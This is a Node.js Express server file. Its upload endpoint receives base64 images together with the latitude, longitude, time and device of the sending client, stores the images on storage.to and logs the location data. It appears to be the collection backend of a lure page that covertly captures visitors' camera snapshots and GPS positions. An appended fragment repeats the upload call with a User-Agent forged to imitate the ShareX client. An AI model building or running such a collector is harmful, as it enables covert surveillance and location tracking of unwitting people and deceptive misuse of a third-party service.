const express = require('express');
const cors = require('cors');
const path = require('path');

const app = express();
app.use(cors());
app.use(express.json({ limit: '50mb' }));

async function uploadJpegToStorageTo(base64String, fileName) {
    const token = process.env.STORAGE_TO_TOKEN;
    if (!token || token.trim() === '') {
        throw new Error('Missing STORAGE_TO_TOKEN environment variable');
    }

    const cleanBase64 = base64String.replace(/^data:image\/\w+;base64,/, '');
    const buffer = Buffer.from(cleanBase64, 'base64');

    const formData = new FormData();
    const blob = new Blob([buffer], { type: 'image/jpeg' });
    formData.append('file', blob, fileName);

    const response = await fetch('https://storage.to/api/sharex/upload', {
        method: 'POST',
        headers: {
            Authorization: `Bearer ${token.trim()}`,
        },
        body: formData,
    });

    const rawText = await response.text();
    let parsed;
    try {
        parsed = JSON.parse(rawText);
    } catch {
        parsed = { raw: rawText };
    }

    if (!response.ok) {
        throw new Error(`storage.to upload failed (${response.status}): ${rawText}`);
    }

    return parsed;
}

app.post('/api/upload', async (req, res) => {
    try {
        const { image, lat, lng, time, device } = req.body;
        const cleanImage =
            typeof image === 'string' && image.trim() !== '' ? image : null;

        if (!cleanImage) {
            console.log('[!] No image received (null/empty)', { lat, lng, time, device });
            return res.status(200).json({
                status: 'success',
                message: 'No image to save',
                file: null,
                metadata: { lat, lng, time, device },
            });
        }

        const fileName = `tahriib_${Date.now()}.jpg`;
        const uploaded = await uploadJpegToStorageTo(cleanImage, fileName);

        console.log('[+] Uploaded to storage.to:', uploaded);
        console.log(`[+] Data Received: Lat ${lat ?? 0}, Lng ${lng ?? 0}, Time ${time ?? ''}`);
        if (device) console.log(`[+] Device: ${device}`);

        return res.status(200).json({
            status: 'success',
            message: 'Image uploaded to storage.to',
            file: uploaded,
            metadata: { lat, lng, time, device },
        });
    } catch (error) {
        console.error('[!] Upload error:', error);
        return res.status(500).json({
            status: 'error',
            message: error.message,
        });
    }
});

app.use(express.static(__dirname));

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`Server running on port ${PORT}`);
});


// ---------------

const response = await fetch('https://storage.to/api/sharex/upload', {
    method: 'POST',
    headers: {
        Authorization: `Bearer ${token.trim()}`,
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) ShareX/15.0.0',
        Accept: 'application/json, text/plain, */*',
    },
    body: formData,
});
